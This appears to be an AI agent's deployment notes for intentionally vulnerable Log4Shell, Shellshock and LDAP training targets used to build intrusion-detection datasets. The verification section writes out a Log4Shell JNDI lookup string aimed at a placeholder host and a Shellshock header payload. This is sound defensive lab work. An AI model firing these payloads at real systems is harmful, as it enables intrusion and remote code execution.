# VulnSvc deployment notes (2026-10-21)

Training-target services for NIDS dataset capture, provisioned by
`pipeline_code/scripts/vulnsvc_controller.py` (status / deploy / verify / remove).
Acceptance tests: `uv run tests/test_vulnsvc.py` (live, both hosts).

| Service | Port | Image | .149 | .150 |
|---|---|---|---|---|
| LDAP (OpenLDAP, base `dc=mist,dc=range`, users alice/bob/carol/svc_backup, anonymous read) | 8085 | osixia/openldap:1.5.0 | UP, verified | UP, verified |
| Log4Shell (log4j-core 2.14.1 / JDK 8u181, logs `X-Api-Version`) | 8086 | ghcr.io/christophetd/log4shell-vulnerable-app | UP, verified | UP, verified |
| Shellshock CGI (Apache + bash 4.2.37, `/cgi-bin/vulnerable`) | 8087 | vulnerables/cve-2014-6271 | UP, verified | UP, verified |

Shellshock's port (8087) was my choice; the brief gave none.

Nothing is blocked. The premise that the range is offline did not hold: both hosts reach
Docker Hub and ghcr.io (a pull from each succeeded). `ensure_image` still checks locally
first and falls back to a hard-timed pull (420 s), and reports `BLOCKED` rather than
faking a deploy if neither works. In a truly air-gapped run, pre-load the three images with
`docker save | docker load` and the same controller works unchanged.

## Verification evidence
- Red (before deploy): `6 failed` (connection refused on 8085/8086/8087 x 2 hosts).
- Green (after deploy): `6 passed`.
- LDAP: anonymous bind + `(objectClass=inetOrgPerson)` search returns the seeded entries; `(uid=*)` works.
  `userPassword` is auth-only (not readable anonymously). Default osixia ACL hid everything from
  anonymous, so `ldap/acl.ldif` is applied post-start via `ldapmodify -Y EXTERNAL` (idempotent).
- Log4Shell: a `${jndi:ldap://<host>:13890/throwaway}` header got HTTP 200 and a TCP connection
  from the app to a throwaway listener on the host. That outbound lookup is the vulnerability signal.
- Shellshock: header `User-Agent: () { :; }; echo; echo CVE-OK` returns `CVE-OK` in the response body.

## Footprint / safety
- Only `vulnsvc_*` containers and `~/vulnsvc/<svc>/` were added. DVWA, bWAPP and modsecurity containers
  were untouched (still Up, :8081/:8082 answer 302). These ports are NOT behind ModSecurity.
- Credentials in the compose and ldif files are deliberately weak demo values (training targets).
- Containers use `restart: unless-stopped`. Removal: `vulnsvc_controller.py remove all`.

## Optional / not done
- Log4Shell full RCE needs a JNDI/LDAP referral + payload server (e.g. marshalsec-style) in the range;
  not deployed. Without it the capture shows the outbound LDAP lookup only.
- Other VulnWeb hosts (.141-.160) were not deployed; pass `--hosts` (and extend DEFAULT_OCTETS) to roll out.
- `verify` for LDAP checks only anonymous bind; the full search check is in the pytest suite.
